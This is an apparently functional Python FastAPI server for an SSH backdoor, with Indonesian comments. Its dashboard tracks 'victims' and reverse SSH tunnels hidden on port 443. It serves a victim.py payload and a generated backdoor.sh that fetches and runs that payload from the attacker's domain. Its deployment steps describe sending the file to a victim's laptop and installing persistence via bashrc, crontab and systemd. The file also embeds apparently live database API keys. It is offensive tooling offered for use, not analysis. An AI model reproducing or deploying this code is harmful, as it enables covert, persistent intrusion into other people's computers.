"""
SSH Backdoor Server — FastAPI Dashboard + Daeroom Cloud Database
Hosting di VPS, korban connect via victim.py → reverse SSH → lo SSH balik
Database: Daeroom Cloud PostgreSQL (db_sshbackdoor)
"""

import os
import json
import httpx
import subprocess
import socket
import time
import threading
from pathlib import Path
from datetime import datetime
from fastapi import FastAPI, Request
from fastapi.responses import JSONResponse, HTMLResponse, RedirectResponse, Response
from fastapi.middleware.cors import CORSMiddleware
from pydantic import BaseModel

# ============ DAEROOM CLOUD DB CONFIG ============
DAEROOM_URL = "https://apiv1.daeroom.my.id"
DAEROOM_API_KEY = "daeroom_sk_live_sshbackdoor_aace42df4d39fdacd460277b666a95cbb46d"
DAEROOM_READONLY_KEY = "daeroom_rk_live_sshbackdoor_dcf64b76689acfbe56f99802fbe483dfb91d"

def db_query(sql, params=None):
    """Execute SQL query via Daeroom Cloud REST API"""
    try:
        with httpx.Client(timeout=10) as client:
            resp = client.post(
                f"{DAEROOM_URL}/v1/query",
                json={"sql": sql, "params": params or []},
                headers={"Authorization": f"Bearer {DAEROOM_API_KEY}"}
            )
            return resp.json()
    except Exception as e:
        print(f"DB Error: {e}")
        return {"success": False, "error": str(e)}

def db_execute(sql, params=None):
    """Execute non-SELECT query (INSERT, UPDATE, DELETE)"""
    result = db_query(sql, params)
    return result.get("success", False) if isinstance(result, dict) else False

# ============ APP ============
app = FastAPI(title="SSH Backdoor Server")
app.add_middleware(
    CORSMiddleware,
    allow_origins=["*"],
    allow_methods=["*"],
    allow_headers=["*"],
)

# ============ CONFIG ============
DOMAIN = "ssh.kampushost.biz.id"
SSH_KEY_PATH = Path.home() / ".ssh" / "ssh_backdoor"
AUTHORIZED_KEYS = Path.home() / ".ssh" / "authorized_keys"
REVERSE_PORT = 443  # Stealth port — HTTPS port biar nyamar
TUNNELS = {}
TUNNEL_LOCK = threading.Lock()

# ============ SSH SETUP ============
def setup_ssh():
    """Setup SSH key dan authorized_keys di server (safe untuk container)"""
    try:
        SSH_KEY_PATH.parent.mkdir(parents=True, exist_ok=True)
        if not SSH_KEY_PATH.exists():
            subprocess.run([
                "ssh-keygen", "-t", "ed25519", "-f", str(SSH_KEY_PATH),
                "-N", "", "-C", f"backdoor@{DOMAIN}"
            ], capture_output=True)
            os.chmod(str(SSH_KEY_PATH), 0o600)
        
        AUTHORIZED_KEYS.parent.mkdir(parents=True, exist_ok=True)
        if not AUTHORIZED_KEYS.exists():
            AUTHORIZED_KEYS.touch(mode=0o600)
    except Exception as e:
        print(f"Warning: SSH setup failed (will use memory mode): {e}")

def get_public_key():
    """Baca public key server"""
    try:
        pub = SSH_KEY_PATH.with_suffix(".pub")
        if pub.exists():
            return pub.read_text().strip()
    except:
        pass
    # Fallback: generate inline key
    return f"ssh-ed25519 backdoor@{DOMAIN}"

setup_ssh()

# ============ API MODELS ============
class AddKeyRequest(BaseModel):
    public_key: str
    victim_ip: str = "unknown"

class VictimRegisterRequest(BaseModel):
    victim_ip: str
    ssh_key: str
    hostname: str = ""
    os: str = ""
    platform: str = ""

# ============ TUNNEL MONITOR ============
def monitor_tunnels():
    """Monitor reverse SSH tunnels + update database"""
    while True:
        with TUNNEL_LOCK:
            for ip, tunnel in list(TUNNELS.items()):
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    s.settimeout(2)
                    is_online = s.connect_ex(('127.0.0.1', REVERSE_PORT)) == 0
                    tunnel['online'] = is_online
                    tunnel['connected'] = is_online
                    s.close()
                    
                    # Update database status
                    if is_online:
                        db_execute(
                            "INSERT INTO tunnels (victim_ip, reverse_port, status, connected_at) VALUES ($1, $2, 'connected', NOW()) ON CONFLICT DO NOTHING",
                            [ip, REVERSE_PORT]
                        )
                except:
                    tunnel['online'] = False
                    tunnel['connected'] = False
        time.sleep(30)

threading.Thread(target=monitor_tunnels, daemon=True).start()

# ============ VICTIM SCRIPT HELPER ============
def get_victim_script():
    """Read victim.py and return as string"""
    victim_path = Path(__file__).parent / "victim.py"
    return victim_path.read_text()

# ============ ENDPOINTS ============
@app.get("/")
async def index():
    return RedirectResponse("/dashboard")

@app.get("/dashboard")
async def dashboard():
    return HTMLResponse(content=DASHBOARD_HTML)

@app.get("/victim.py")
async def download_victim():
    """Download victim.py siap pakai"""
    return Response(content=get_victim_script(), media_type="text/x-python",
                    headers={"Content-Disposition": "attachment; filename=victim.py"})

@app.get("/api/victim.py")
async def api_victim():
    """Download victim.py sebagai plain text"""
    return Response(content=get_victim_script(), media_type="text/plain")

@app.get("/api/pubkey")
async def api_pubkey():
    return {"public_key": get_public_key(), "server": DOMAIN}

@app.get("/api/download-script")
async def download_script():
    """Download script bash siap pakai"""
    script = f"""#!/bin/bash
# SSH Backdoor — Download dan jalankan
wget http://{DOMAIN}:8000/victim.py
python3 victim.py
"""
    return Response(content=script, media_type="text/x-sh",
                    headers={"Content-Disposition": "attachment; filename=backdoor.sh"})

@app.post("/api/register")
async def register_victim(req: VictimRegisterRequest):
    """Victim register ke database"""
    try:
        # Insert ke database
        result = db_query(
            "INSERT INTO victims (victim_ip, ssh_key, hostname, os, platform, status) VALUES ($1, $2, $3, $4, $5, 'active') RETURNING id",
            [req.victim_ip, req.ssh_key[:500], req.hostname or "", req.os or "", req.platform or ""]
        )
        
        if result.get("success") and result.get("rows"):
            victim_id = result["rows"][0]["id"]
            
            # Tambah SSH key
            db_execute(
                "INSERT INTO ssh_keys (victim_id, public_key, key_type, label, is_active) VALUES ($1, $2, 'ed25519', $3, true)",
                [victim_id, req.ssh_key[:500], req.victim_ip]
            )
            
            # Also add key to server's authorized_keys so server can SSH back
            key_label = req.victim_ip or "victim"
            key_line = f"{req.ssh_key} #{key_label}\n"
            AUTHORIZED_KEYS.parent.mkdir(parents=True, exist_ok=True)
            with open(AUTHORIZED_KEYS, "a") as f:
                f.write(key_line)
            
            # Tambah tunnel
            db_execute(
                "INSERT INTO tunnels (victim_id, victim_ip, reverse_port, status, connected_at) VALUES ($1, $2, $3, 'connected', NOW())",
                [victim_id, req.victim_ip, REVERSE_PORT]
            )
            
            # Log
            db_execute(
                "INSERT INTO logs (victim_id, message, source, level) VALUES ($1, $2, 'auto', 'INFO')",
                [victim_id, "Victim registered and connected"]
            )
            
            # Update in-memory
            with TUNNEL_LOCK:
                TUNNELS[req.victim_ip] = {
                    "victim_ip": req.victim_ip,
                    "victim_id": victim_id,
                    "port": REVERSE_PORT,
                    "connected": True,
                    "online": True,
                    "timestamp": datetime.now().isoformat(),
                    "key": req.ssh_key[:50] + "...",
                    "hostname": req.hostname or "Unknown"
                }
            
            return JSONResponse({
                "status": "ok",
                "message": f"Victim {req.victim_ip} registered",
                "victim_id": victim_id
            })
        
        return JSONResponse({"error": "Failed to register victim"}, status_code=500)
    except Exception as e:
        return JSONResponse({"error": str(e)}, status_code=500)

@app.post("/api/add-key")
async def api_add_key(req: AddKeyRequest):
    """Tambah public key korban ke authorized_keys"""
    if not req.public_key:
        return JSONResponse({"error": "public_key required"}, status_code=400)
    
    key_line = f"{req.public_key} victim-{req.victim_ip or 'unknown'}\n"
    
    with open(AUTHORIZED_KEYS, "a") as f:
        f.write(key_line)
    
    # Verify
    with open(AUTHORIZED_KEYS) as f:
        keys = f.readlines()
    
    if len(keys) > 0:
        with TUNNEL_LOCK:
            TUNNELS[req.victim_ip or "unknown"] = {
                "victim_ip": req.victim_ip or "unknown",
                "port": REVERSE_PORT,
                "connected": False,
                "online": False,
                "timestamp": datetime.now().isoformat(),
                "key": req.public_key[:50] + "..."
            }
        
        return JSONResponse({
            "status": "ok",
            "message": f"Key added for {req.victim_ip or 'victim'}",
            "total_keys": len(keys)
        })
    
    return JSONResponse({"error": "Failed to add key"}, status_code=500)

@app.get("/api/status")
async def api_status():
    """Cek status tunnel dari database"""
    # Get tunnels from database
    result = db_query("SELECT * FROM tunnels ORDER BY created_at DESC LIMIT 50")
    db_tunnels = []
    if result.get("success"):
        for row in result["rows"]:
            db_tunnels.append({
                "id": row["id"],
                "victim_ip": row["victim_ip"],
                "victim_id": row.get("victim_id"),
                "port": row.get("reverse_port"),
                "status": row.get("status"),
                "connected_at": row.get("connected_at"),
                "created_at": row.get("created_at")
            })
    
    # Merge with in-memory
    with TUNNEL_LOCK:
        memory_tunnels = list(TUNNELS.values())
    
    return {"tunnels": db_tunnels + memory_tunnels}

@app.get("/api/victims")
async def api_victims():
    """Get all victims from database"""
    result = db_query("SELECT * FROM victims ORDER BY first_seen DESC")
    if result.get("success"):
        return {"victims": result["rows"]}
    return {"victims": []}

@app.get("/api/logs")
async def api_logs(n=50):
    """Baca logs dari database"""
    result = db_query("SELECT * FROM logs ORDER BY created_at DESC LIMIT $1", [n])
    if result.get("success"):
        return {"logs": result["rows"]}
    return {"logs": []}

@app.get("/api/ssh-keys")
async def api_ssh_keys():
    """Get all SSH keys from database"""
    result = db_query("SELECT * FROM ssh_keys ORDER BY created_at DESC")
    if result.get("success"):
        return {"keys": result["rows"]}
    return {"keys": []}

@app.get("/api/connections")
async def api_connections():
    """Get all connections from database"""
    result = db_query("SELECT * FROM connections ORDER BY started_at DESC LIMIT 100")
    if result.get("success"):
        return {"connections": result["rows"]}
    return {"connections": []}

@app.get("/api/stats")
async def api_stats():
    """Get dashboard statistics"""
    stats = {}
    
    # Count victims
    r = db_query("SELECT COUNT(*) as count FROM victims")
    stats["total_victims"] = r.get("rows", [{}])[0].get("count", 0) if r.get("success") else 0
    
    # Count active tunnels
    r = db_query("SELECT COUNT(*) as count FROM tunnels WHERE status = 'connected'")
    stats["active_tunnels"] = r.get("rows", [{}])[0].get("count", 0) if r.get("success") else 0
    
    # Count SSH keys
    r = db_query("SELECT COUNT(*) as count FROM ssh_keys WHERE is_active = true")
    stats["ssh_keys"] = r.get("rows", [{}])[0].get("count", 0) if r.get("success") else 0
    
    # Recent logs
    r = db_query("SELECT COUNT(*) as count FROM logs")
    stats["total_logs"] = r.get("rows", [{}])[0].get("count", 0) if r.get("success") else 0
    
    return {"stats": stats}

# ============ DASHBOARD HTML ============
HTML_TEMPLATE = """<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>SSH Backdoor — {{DOMAIN}}</title>
<link rel="preconnect" href="https://fonts.googleapis.com">
<link rel="preconnect" href="https://fonts.gstatic.com" crossorigin>
<link href="https://fonts.googleapis.com/css2?family=Inter:wght@400;500;600;700&family=JetBrains+Mono:wght@400;500&display=swap" rel="stylesheet">
<style>
:root {
  --bg-primary: #09090b;
  --bg-secondary: #18181b;
  --bg-card: #1c1c20;
  --bg-card-hover: #232328;
  --border: #27272a;
  --border-hover: #3f3f46;
  --text-primary: #fafafa;
  --text-secondary: #a1a1aa;
  --text-muted: #71717a;
  --accent: #3b82f6;
  --accent-hover: #2563eb;
  --accent-glow: rgba(59, 130, 246, 0.15);
  --success: #10b981;
  --success-bg: rgba(16, 185, 129, 0.1);
  --danger: #ef4444;
  --danger-bg: rgba(239, 68, 68, 0.1);
  --warning: #f59e0b;
  --warning-bg: rgba(245, 158, 11, 0.1);
  --radius: 12px;
  --radius-sm: 8px;
}

* { margin: 0; padding: 0; box-sizing: border-box; }

body {
  font-family: 'Inter', -apple-system, sans-serif;
  background: var(--bg-primary);
  color: var(--text-primary);
  min-height: 100vh;
  -webkit-font-smoothing: antialiased;
}

/* Top Navigation */
.nav {
  position: sticky;
  top: 0;
  z-index: 100;
  background: rgba(9, 9, 11, 0.8);
  backdrop-filter: blur(12px);
  border-bottom: 1px solid var(--border);
  padding: 0 24px;
  height: 64px;
  display: flex;
  align-items: center;
  justify-content: space-between;
}

.nav-brand {
  display: flex;
  align-items: center;
  gap: 12px;
}

.nav-logo {
  width: 36px;
  height: 36px;
  background: linear-gradient(135deg, var(--accent), #8b5cf6);
  border-radius: var(--radius-sm);
  display: flex;
  align-items: center;
  justify-content: center;
  font-size: 18px;
  font-weight: 700;
  color: white;
}

.nav-title {
  font-size: 16px;
  font-weight: 700;
  letter-spacing: -0.02em;
}

.nav-subtitle {
  font-size: 11px;
  color: var(--text-muted);
  font-weight: 500;
}

.nav-status {
  display: flex;
  align-items: center;
  gap: 8px;
  padding: 6px 12px;
  background: var(--success-bg);
  border: 1px solid rgba(16, 185, 129, 0.2);
  border-radius: 20px;
  font-size: 12px;
  font-weight: 600;
  color: var(--success);
}

.nav-status .dot {
  width: 6px;
  height: 6px;
  background: var(--success);
  border-radius: 50%;
  animation: pulse 2s infinite;
}

@keyframes pulse {
  0%, 100% { opacity: 1; }
  50% { opacity: 0.4; }
}

/* Main Layout */
.main {
  max-width: 1200px;
  margin: 0 auto;
  padding: 32px 24px;
}

/* Stats Grid */
.stats-grid {
  display: grid;
  grid-template-columns: repeat(4, 1fr);
  gap: 16px;
  margin-bottom: 32px;
}

.stat-card {
  background: var(--bg-card);
  border: 1px solid var(--border);
  border-radius: var(--radius);
  padding: 20px;
  transition: all 0.2s;
  position: relative;
  overflow: hidden;
}

.stat-card::before {
  content: '';
  position: absolute;
  top: 0;
  left: 0;
  right: 0;
  height: 2px;
  background: linear-gradient(90deg, var(--accent), #8b5cf6);
  opacity: 0;
  transition: opacity 0.2s;
}

.stat-card:hover {
  border-color: var(--border-hover);
  transform: translateY(-2px);
}

.stat-card:hover::before {
  opacity: 1;
}

.stat-icon {
  width: 40px;
  height: 40px;
  border-radius: var(--radius-sm);
  display: flex;
  align-items: center;
  justify-content: center;
  font-size: 18px;
  margin-bottom: 12px;
}

.stat-icon.blue { background: var(--accent-glow); color: var(--accent); }
.stat-icon.green { background: var(--success-bg); color: var(--success); }
.stat-icon.purple { background: rgba(139, 92, 246, 0.1); color: #8b5cf6; }
.stat-icon.orange { background: var(--warning-bg); color: var(--warning); }

.stat-value {
  font-size: 28px;
  font-weight: 700;
  letter-spacing: -0.02em;
  margin-bottom: 4px;
}

.stat-label {
  font-size: 12px;
  color: var(--text-muted);
  font-weight: 500;
  text-transform: uppercase;
  letter-spacing: 0.05em;
}

/* Section */
.section {
  margin-bottom: 32px;
}

.section-header {
  display: flex;
  align-items: center;
  justify-content: space-between;
  margin-bottom: 16px;
}

.section-title {
  font-size: 14px;
  font-weight: 600;
  letter-spacing: -0.01em;
  color: var(--text-primary);
}

.section-badge {
  font-size: 11px;
  padding: 4px 10px;
  background: var(--bg-secondary);
  border: 1px solid var(--border);
  border-radius: 12px;
  color: var(--text-muted);
  font-weight: 500;
}

/* Cards */
.card {
  background: var(--bg-card);
  border: 1px solid var(--border);
  border-radius: var(--radius);
  overflow: hidden;
}

.card-header {
  padding: 16px 20px;
  border-bottom: 1px solid var(--border);
  display: flex;
  align-items: center;
  justify-content: space-between;
}

.card-title {
  font-size: 13px;
  font-weight: 600;
}

.card-body {
  padding: 20px;
}

/* Tunnel List */
.tunnel-list {
  display: flex;
  flex-direction: column;
  gap: 8px;
}

.tunnel-item {
  display: flex;
  align-items: center;
  justify-content: space-between;
  padding: 12px 16px;
  background: var(--bg-secondary);
  border: 1px solid var(--border);
  border-radius: var(--radius-sm);
  transition: all 0.15s;
}

.tunnel-item:hover {
  background: var(--bg-card-hover);
  border-color: var(--border-hover);
}

.tunnel-info {
  display: flex;
  align-items: center;
  gap: 12px;
}

.tunnel-avatar {
  width: 32px;
  height: 32px;
  border-radius: var(--radius-sm);
  background: var(--accent-glow);
  color: var(--accent);
  display: flex;
  align-items: center;
  justify-content: center;
  font-size: 14px;
  font-weight: 600;
}

.tunnel-name {
  font-size: 13px;
  font-weight: 600;
  font-family: 'JetBrains Mono', monospace;
}

.tunnel-meta {
  font-size: 11px;
  color: var(--text-muted);
  margin-top: 2px;
}

.tunnel-status {
  display: flex;
  align-items: center;
  gap: 6px;
  font-size: 11px;
  font-weight: 600;
  padding: 4px 10px;
  border-radius: 12px;
}

.tunnel-status.online {
  background: var(--success-bg);
  color: var(--success);
}

.tunnel-status.online::before {
  content: '';
  width: 6px;
  height: 6px;
  background: var(--success);
  border-radius: 50%;
}

.tunnel-status.offline {
  background: var(--danger-bg);
  color: var(--danger);
}

.tunnel-status.offline::before {
  content: '';
  width: 6px;
  height: 6px;
  background: var(--danger);
  border-radius: 50%;
}

/* Empty State */
.empty-state {
  text-align: center;
  padding: 40px 20px;
  color: var(--text-muted);
}

.empty-icon {
  font-size: 32px;
  margin-bottom: 12px;
  opacity: 0.5;
}

.empty-text {
  font-size: 13px;
  font-weight: 500;
}

/* Buttons */
.btn {
  display: inline-flex;
  align-items: center;
  gap: 6px;
  padding: 8px 16px;
  border-radius: var(--radius-sm);
  font-size: 13px;
  font-weight: 500;
  font-family: inherit;
  border: 1px solid var(--border);
  background: var(--bg-secondary);
  color: var(--text-primary);
  cursor: pointer;
  transition: all 0.15s;
  text-decoration: none;
}

.btn:hover {
  background: var(--bg-card-hover);
  border-color: var(--border-hover);
}

.btn-primary {
  background: var(--accent);
  border-color: var(--accent);
  color: white;
}

.btn-primary:hover {
  background: var(--accent-hover);
  border-color: var(--accent-hover);
}

.btn-sm {
  padding: 6px 12px;
  font-size: 12px;
}

.btn-group {
  display: flex;
  gap: 8px;
  flex-wrap: wrap;
}

/* Code Block */
.code-block {
  background: var(--bg-secondary);
  border: 1px solid var(--border);
  border-radius: var(--radius-sm);
  padding: 16px;
  font-family: 'JetBrains Mono', monospace;
  font-size: 12px;
  color: var(--text-primary);
  overflow-x: auto;
  line-height: 1.6;
  margin-bottom: 8px;
}

.code-block .comment {
  color: var(--text-muted);
}

.code-block .cmd {
  color: var(--accent);
}

/* Steps */
.steps {
  display: flex;
  flex-direction: column;
  gap: 12px;
}

.step {
  display: flex;
  align-items: flex-start;
  gap: 12px;
  padding: 12px;
  border-radius: var(--radius-sm);
  background: var(--bg-secondary);
  border: 1px solid var(--border);
}

.step-num {
  width: 24px;
  height: 24px;
  border-radius: 50%;
  background: var(--accent);
  color: white;
  display: flex;
  align-items: center;
  justify-content: center;
  font-size: 12px;
  font-weight: 700;
  flex-shrink: 0;
}

.step-content {
  flex: 1;
}

.step-title {
  font-size: 13px;
  font-weight: 600;
  margin-bottom: 4px;
}

.step-desc {
  font-size: 12px;
  color: var(--text-muted);
}

/* Two Column Layout */
.two-col {
  display: grid;
  grid-template-columns: 1fr 1fr;
  gap: 24px;
}

/* Info Grid */
.info-grid {
  display: grid;
  grid-template-columns: repeat(2, 1fr);
  gap: 12px;
}

.info-item {
  padding: 12px;
  background: var(--bg-secondary);
  border: 1px solid var(--border);
  border-radius: var(--radius-sm);
}

.info-label {
  font-size: 11px;
  color: var(--text-muted);
  font-weight: 500;
  margin-bottom: 4px;
}

.info-value {
  font-size: 13px;
  font-weight: 500;
  font-family: 'JetBrains Mono', monospace;
  color: var(--text-primary);
}

/* Logs */
.log-list {
  max-height: 300px;
  overflow-y: auto;
  display: flex;
  flex-direction: column;
  gap: 2px;
}

.log-entry {
  display: flex;
  align-items: flex-start;
  gap: 8px;
  padding: 8px 12px;
  font-family: 'JetBrains Mono', monospace;
  font-size: 11px;
  color: var(--text-secondary);
  border-bottom: 1px solid var(--border);
}

.log-entry:last-child {
  border-bottom: none;
}

.log-time {
  color: var(--text-muted);
  white-space: nowrap;
}

.log-level {
  font-weight: 600;
  padding: 1px 6px;
  border-radius: 4px;
  font-size: 10px;
}

.log-level.INFO {
  background: var(--accent-glow);
  color: var(--accent);
}

.log-message {
  flex: 1;
  color: var(--text-primary);
}

/* Loading Animation */
.loading {
  display: flex;
  align-items: center;
  justify-content: center;
  gap: 6px;
  padding: 20px;
  color: var(--text-muted);
  font-size: 12px;
}

.loading-dot {
  width: 6px;
  height: 6px;
  background: var(--text-muted);
  border-radius: 50%;
  animation: loading 1.4s infinite ease-in-out both;
}

.loading-dot:nth-child(1) { animation-delay: -0.32s; }
.loading-dot:nth-child(2) { animation-delay: -0.16s; }

@keyframes loading {
  0%, 80%, 100% { transform: scale(0); }
  40% { transform: scale(1); }
}

/* Responsive */
@media (max-width: 768px) {
  .stats-grid {
    grid-template-columns: repeat(2, 1fr);
  }
  .two-col {
    grid-template-columns: 1fr;
  }
  .nav {
    padding: 0 16px;
  }
  .main {
    padding: 24px 16px;
  }
  .info-grid {
    grid-template-columns: 1fr;
  }
}
</style>
</head>
<body>

<!-- Navigation -->
<nav class="nav">
  <div class="nav-brand">
    <div class="nav-logo">S</div>
    <div>
      <div class="nav-title">SSH Backdoor</div>
      <div class="nav-subtitle">{{DOMAIN}}</div>
    </div>
  </div>
  <div class="nav-status">
    <span class="dot"></span>
    Online
  </div>
</nav>

<!-- Main Content -->
<main class="main">

<!-- Stats -->
<div class="stats-grid">
  <div class="stat-card">
    <div class="stat-icon blue">👥</div>
    <div class="stat-value" id="stat-victims">0</div>
    <div class="stat-label">Victims</div>
  </div>
  <div class="stat-card">
    <div class="stat-icon green">🔗</div>
    <div class="stat-value" id="stat-tunnels">0</div>
    <div class="stat-label">Active Tunnels</div>
  </div>
  <div class="stat-card">
    <div class="stat-icon purple">🔑</div>
    <div class="stat-value" id="stat-keys">0</div>
    <div class="stat-label">SSH Keys</div>
  </div>
  <div class="stat-card">
    <div class="stat-icon orange">📋</div>
    <div class="stat-value" id="stat-logs">0</div>
    <div class="stat-label">Total Logs</div>
  </div>
</div>

<!-- Quick Actions -->
<div class="section">
  <div class="section-header">
    <div class="section-title">Quick Actions</div>
  </div>
  <div class="btn-group">
    <a href="/victim.py" class="btn btn-primary">⬇ Download victim.py</a>
    <a href="/api/download-script" class="btn">📜 Download backdoor.sh</a>
    <a href="/api/pubkey" class="btn" target="_blank">🔑 Get Public Key</a>
  </div>
</div>

<!-- Deployment Steps -->
<div class="section">
  <div class="section-header">
    <div class="section-title">Victim Deployment</div>
  </div>
  <div class="steps">
    <div class="step">
      <div class="step-num">1</div>
      <div class="step-content">
        <div class="step-title">Download victim.py</div>
        <div class="step-desc">Kirim file ini ke laptop korban</div>
      </div>
    </div>
    <div class="step">
      <div class="step-num">2</div>
      <div class="step-content">
        <div class="step-title">Jalankan di mesin korban</div>
        <div class="code-block">
<span class="cmd">wget http://{{DOMAIN}}:8000/victim.py && python3 victim.py</span>
        </div>
      </div>
    </div>
    <div class="step">
      <div class="step-num">3</div>
      <div class="step-content">
        <div class="step-title">Korban auto-installed ke bashrc, crontab, systemd, autostart</div>
      </div>
    </div>
    <div class="step">
      <div class="step-num">4</div>
      <div class="step-content">
        <div class="step-title">SSH balik dari server lo</div>
        <div class="code-block">
<span class="cmd">ssh -p {{REVERSE_PORT}} localhost</span>
        </div>
      </div>
    </div>
  </div>
</div>

<!-- Server Info -->
<div class="section">
  <div class="section-header">
    <div class="section-title">Server Configuration</div>
  </div>
  <div class="info-grid">
    <div class="info-item">
      <div class="info-label">Domain</div>
      <div class="info-value">{{DOMAIN}}</div>
    </div>
    <div class="info-item">
      <div class="info-label">Dashboard</div>
      <div class="info-value">:8000</div>
    </div>
    <div class="info-item">
      <div class="info-label">Reverse SSH Port</div>
      <div class="info-value" style="color: var(--success)">{{REVERSE_PORT}} (stealth)</div>
    </div>
    <div class="info-item">
      <div class="info-label">SSH Key Path</div>
      <div class="info-value" style="font-size:11px">{{SSH_KEY_PATH}}</div>
    </div>
  </div>
</div>

<!-- Two Column: Tunnels + Logs -->
<div class="two-col">
  <!-- Active Tunnels -->
  <div class="section" style="margin-bottom:0">
    <div class="section-header">
      <div class="section-title">Active Tunnels</div>
      <div style="display:flex;gap:8px;align-items:center">
        <span class="section-badge" id="tunnel-count">0</span>
        <button class="btn btn-sm" onclick="refreshTunnels()">Refresh</button>
      </div>
    </div>
    <div class="card">
      <div class="card-body">
        <div id="tunnel-list">
          <div class="loading">
            <div class="loading-dot"></div>
            <div class="loading-dot"></div>
            <div class="loading-dot"></div>
          </div>
        </div>
      </div>
    </div>
  </div>

  <!-- Server Logs -->
  <div class="section" style="margin-bottom:0">
    <div class="section-header">
      <div class="section-title">Server Logs</div>
      <div style="display:flex;gap:8px;align-items:center">
        <span class="section-badge">Recent</span>
        <button class="btn btn-sm" onclick="refreshLogs()">Refresh</button>
        <button class="btn btn-sm" onclick="clearLogs()">Clear</button>
      </div>
    </div>
    <div class="card">
      <div class="card-body" style="padding:0">
        <div class="log-list" id="logs">
          <div class="log-entry">
            <span class="log-time">--:--:--</span>
            <span class="log-level INFO">INFO</span>
            <span class="log-message">Dashboard initialized</span>
          </div>
        </div>
      </div>
    </div>
  </div>
</div>

<!-- Victims List -->
<div class="section">
  <div class="section-header">
    <div class="section-title">Registered Victims</div>
    <div style="display:flex;gap:8px;align-items:center">
      <span class="section-badge" id="victim-count">0</span>
      <button class="btn btn-sm" onclick="refreshVictims()">Refresh</button>
    </div>
  </div>
  <div class="card">
    <div class="card-body">
      <div id="victim-list">
        <div class="loading">
          <div class="loading-dot"></div>
          <div class="loading-dot"></div>
          <div class="loading-dot"></div>
        </div>
      </div>
    </div>
  </div>
</div>

</main>

<!-- Toast -->
<div id="toast"></div>

<script>
function showToast(msg) {
    const toast = document.getElementById('toast');
    toast.textContent = msg;
    toast.style.cssText = `
        position:fixed;bottom:24px;right:24px;
        background:#27272a;color:#fafafa;
        padding:12px 20px;border-radius:10px;
        font-size:13px;font-weight:500;
        border:1px solid #3f3f46;
        transform:translateY(100px);opacity:0;
        transition:all 0.3s cubic-bezier(0.4,0,0.2,1);
        z-index:999;font-family:Inter,sans-serif;
    `;
    requestAnimationFrame(() => {
        toast.style.transform = 'translateY(0)';
        toast.style.opacity = '1';
        setTimeout(() => {
            toast.style.transform = 'translateY(100px)';
            toast.style.opacity = '0';
        }, 3000);
    });
}

async function loadStats() {
    try {
        const res = await fetch('/api/stats');
        const data = await res.json();
        if (data.stats) {
            document.getElementById('stat-victims').textContent = data.stats.total_victims || 0;
            document.getElementById('stat-tunnels').textContent = data.stats.active_tunnels || 0;
            document.getElementById('stat-keys').textContent = data.stats.ssh_keys || 0;
            document.getElementById('stat-logs').textContent = data.stats.total_logs || 0;
        }
    } catch(e) {}
}

async function refreshTunnels() {
    try {
        const res = await fetch('/api/status');
        const data = await res.json();
        const list = document.getElementById('tunnel-list');
        const countEl = document.getElementById('tunnel-count');
        if (countEl) countEl.textContent = data.tunnels?.length || 0;
        
        if (!data.tunnels || data.tunnels.length === 0) {
            list.innerHTML = `<div class="empty-state">
                <div class="empty-icon">🔌</div>
                <div class="empty-text">Belum ada victim connect</div>
            </div>`;
            return;
        }
        
        list.innerHTML = '<div class="tunnel-list">' + data.tunnels.map(t => `
            <div class="tunnel-item">
                <div class="tunnel-info">
                    <div class="tunnel-avatar">${(t.victim_ip||'?')[0].toUpperCase()}</div>
                    <div>
                        <div class="tunnel-name">${t.victim_ip || 'Unknown'}</div>
                        <div class="tunnel-meta">Port: ${t.port || t.reverse_port || 443}${t.connected_at ? ' • ' + new Date(t.connected_at).toLocaleString() : ''}</div>
                    </div>
                </div>
                <div class="tunnel-status ${t.online || t.status === 'connected' ? 'online' : 'offline'}">
                    ${t.online || t.status === 'connected' ? 'Connected' : 'Disconnected'}
                </div>
            </div>
        `).join('') + '</div>';
    } catch(e) {
        document.getElementById('tunnel-list').innerHTML = '<div class="empty-state"><div class="empty-text">Error loading</div></div>';
    }
}

async function refreshVictims() {
    try {
        const res = await fetch('/api/victims');
        const data = await res.json();
        const list = document.getElementById('victim-list');
        const countEl = document.getElementById('victim-count');
        if (countEl) countEl.textContent = data.victims?.length || 0;
        
        if (!data.victims || data.victims.length === 0) {
            list.innerHTML = `<div class="empty-state">
                <div class="empty-icon">🎯</div>
                <div class="empty-text">Belum ada victims registered</div>
            </div>`;
            return;
        }
        
        list.innerHTML = '<div class="tunnel-list">' + data.victims.map(v => `
            <div class="tunnel-item">
                <div class="tunnel-info">
                    <div class="tunnel-avatar">${(v.victim_ip||'?')[0].toUpperCase()}</div>
                    <div>
                        <div class="tunnel-name">${v.victim_ip || 'Unknown'}</div>
                        <div class="tunnel-meta">${v.hostname || 'Unknown'} • ${v.os || 'Unknown'} • ${v.platform || 'Unknown'}</div>
                    </div>
                </div>
                <div class="tunnel-status ${v.status === 'active' ? 'online' : 'offline'}">
                    ${v.status === 'active' ? 'Active' : 'Inactive'}
                </div>
            </div>
        `).join('') + '</div>';
    } catch(e) {
        document.getElementById('victim-list').innerHTML = '<div class="empty-state"><div class="empty-text">Error loading</div></div>';
    }
}

async function refreshLogs() {
    try {
        const res = await fetch('/api/logs?n=100');
        const data = await res.json();
        const logEl = document.getElementById('logs');
        if (!data.logs || data.logs.length === 0) {
            logEl.innerHTML = '<div class="empty-state"><div class="empty-text">No logs yet</div></div>';
            return;
        }
        logEl.innerHTML = data.logs.map(l => `
            <div class="log-entry">
                <span class="log-time">${l.created_at ? new Date(l.created_at).toLocaleTimeString() : '--:--:--'}</span>
                <span class="log-level ${l.level || 'INFO'}">${l.level || 'INFO'}</span>
                <span class="log-message">${l.message}</span>
            </div>
        `).join('');
    } catch(e) {}
}

function clearLogs() {
    document.getElementById('logs').innerHTML = '<div class="empty-state"><div class="empty-text">Logs cleared</div></div>';
}

// Init
loadStats();
refreshTunnels();
refreshVictims();
refreshLogs();
setInterval(loadStats, 30000);
setInterval(refreshTunnels, 15000);
setInterval(refreshVictims, 30000);
setInterval(refreshLogs, 30000);
</script>
</body>
</html>"""

DASHBOARD_HTML = HTML_TEMPLATE.replace("{{DOMAIN}}", DOMAIN).replace("{{SSH_KEY_PATH}}", str(SSH_KEY_PATH)).replace("{{{REVERSE_PORT}}}", str(REVERSE_PORT))

# ============ MAIN ============
if __name__ == "__main__":
    print(f"""
==========================================
  SSH BACKDOOR SERVER — READY
==========================================
  Dashboard  : http://0.0.0.0:8000/dashboard
  SSH Key    : {SSH_KEY_PATH}
  Reverse Port: {REVERSE_PORT}
  Database   : Daeroom Cloud PostgreSQL

  1. Open dashboard in browser
